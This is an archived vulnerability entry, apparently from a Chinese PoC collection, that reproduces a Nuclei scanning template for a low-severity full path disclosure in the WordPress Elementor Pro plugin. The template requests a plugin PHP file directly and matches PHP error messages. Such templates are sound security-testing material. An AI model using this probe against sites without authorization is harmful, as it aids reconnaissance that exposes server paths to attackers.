---
title: 'wp-elementor-pro-fpd: WordPress Elementor Pro - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Elementor Pro
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-elementor-pro-fpd.yaml
biupoc_url: https://poc.biu.life/ti/EJu9LHzERRnvpGWK40BEPUQzExN-FJo2llwHHf5LduIsKiuojRGEQg_Stul74hLaxUM4VNNVyqu7gw3xCD6hdkwMPb0OSAibJ-iGsRHfHQIFqYOyEW0
references:
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20874496038
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20792816593
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/f849f79d6235e68d2231555a4b579d982fe5c050
- https://nvd.nist.gov/vuln/detail/CVE-2024-8494
- https://www.wordfence.com/threat-intel/vulnerabilities/id/94ada60f-1e20-454e-a9d7-7849be764d81?source=cve
---

# wp-elementor-pro-fpd: WordPress Elementor Pro - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EJu9LHzERRnvpGWK40BEPUQzExN-FJo2llwHHf5LduIsKiuojRGEQg_Stul74hLaxUM4VNNVyqu7gw3xCD6hdkwMPb0OSAibJ-iGsRHfHQIFqYOyEW0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Elementor Pro
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin Elementor Pro plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-elementor-pro-fpd

info:
  name: WordPress Elementor Pro - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Elementor Pro plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://elementor.com/pro/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/elementor-pro"
  tags: wp,wordpress,wp-plugin,fpd,elementor-pro,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/elementor-pro/modules/notes/notifications/views/email.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "elementor-pro")'
        condition: and
# digest: 4a0a00473045022100fa2c506d6c22f2b038006f9deeedfcf9bc0074e61c277856608871999a47817d02200b30dcb166c7fc7a7e3aff09007fa5cfdde89b79337ddce820479092c6a80ade:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-elementor-pro-fpd-wordpress-elementor-pro-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-elementor-pro-fpd-wordpress-elementor-pro-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-elementor-pro-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20874496038
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20792816593
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.7
- https://cve.imfht.com/poc_detail/f849f79d6235e68d2231555a4b579d982fe5c050
- https://nvd.nist.gov/vuln/detail/CVE-2024-8494
- https://www.wordfence.com/threat-intel/vulnerabilities/id/94ada60f-1e20-454e-a9d7-7849be764d81?source=cve
